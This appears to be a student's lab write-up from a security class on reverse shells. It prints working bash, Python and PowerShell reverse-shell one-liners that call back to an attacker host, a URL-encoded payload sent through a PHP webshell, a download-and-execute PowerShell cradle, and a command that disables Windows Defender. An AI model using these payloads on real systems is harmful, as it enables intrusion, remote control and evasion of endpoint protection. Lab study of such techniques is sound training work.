# Class Activity 8.2 – Reverse Shells
**Date:** March 24, 2026

## What is a Reverse Shell?
A reverse shell flips the normal connection direction — instead of the attacker 
connecting to the target, the target connects back to the attacker. This bypasses 
firewall ingress rules since outbound (egress) traffic is usually unrestricted.

## Techniques Used

### 1. Bash Reverse Shell (Linux/Rocky)
SSH into Rocky, then run:
```bash
/bin/bash -i >& /dev/tcp/10.0.17.21/4449 0>&1
```
On Kali, catch with: `nc -nlvp 4449`

This uses bash's built-in `/dev/tcp` — no tools need to be uploaded.

### 2. PHP Webshell → Reverse Shell (Pippen)
Triggered via curl through an existing PHP backdoor:
```bash
curl "http://10.0.5.25/upload/simple-backdoor.php?cmd=%2Fbin%2Fbash+-i+%3E%26+%2Fdev%2Ftcp%2F10.0.17.21%2F4449+0%3E%261"
```
Connection came back as `apache` user — the web server's account.

### 3. PowerShell Reverse Shell (Windows)
Windows Defender blocked the initial attempt with `ScriptContainedMaliciousContent`.

**Disabling Defender:**
```powershell
Set-MpPreference -DisableRealtimeMonitoring 1
```
Or via GUI: Windows Security → Virus & threat protection → 
Manage settings → Real-time protection Off.

Served the shell script via Python HTTP server on Kali:
```bash
nano /tmp/shell.ps1  # paste the PowerShell payload
python3 -m http.server 8080
```
On Windows:
```powershell
IEX(New-Object Net.WebClient).DownloadString('http://10.0.17.21:8080/shell.ps1')
```
Result: `whoami` returned `desktop-64la2ve\charles`

### 4. Python3 Reverse Shell (Rocky)
```bash
python3 -c 'import socket,subprocess,os;s=socket.socket(
socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.0.17.21",4449));
os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);
subprocess.call(["/bin/bash","-i"])'
```
`id` output confirmed: `uid=351400694(charles.batista@cyber.local)`

## Key Takeaways
- Reverse shells bypass firewalls because outbound traffic is usually allowed
- Living off the land (bash /dev/tcp) leaves minimal forensic footprint
- Windows Defender catches common PowerShell payloads — AV evasion is critical
- Webshells provide persistent footholds to launch further attacks
- All reverse shell traffic over nc is **plaintext** — visible in Wireshark

## Reflections
- URL encoding was tricky — `>` must be `%3E` and `&` must be `%26`
- Pasting PowerShell commands directly breaks due to quote interpretation
- Serving payloads via HTTP is cleaner than inline command execution
- Want to explore: encrypted reverse shells (socat with SSL, or Meterpreter)
- Want to learn more about AV evasion techniques beyond just disabling Defender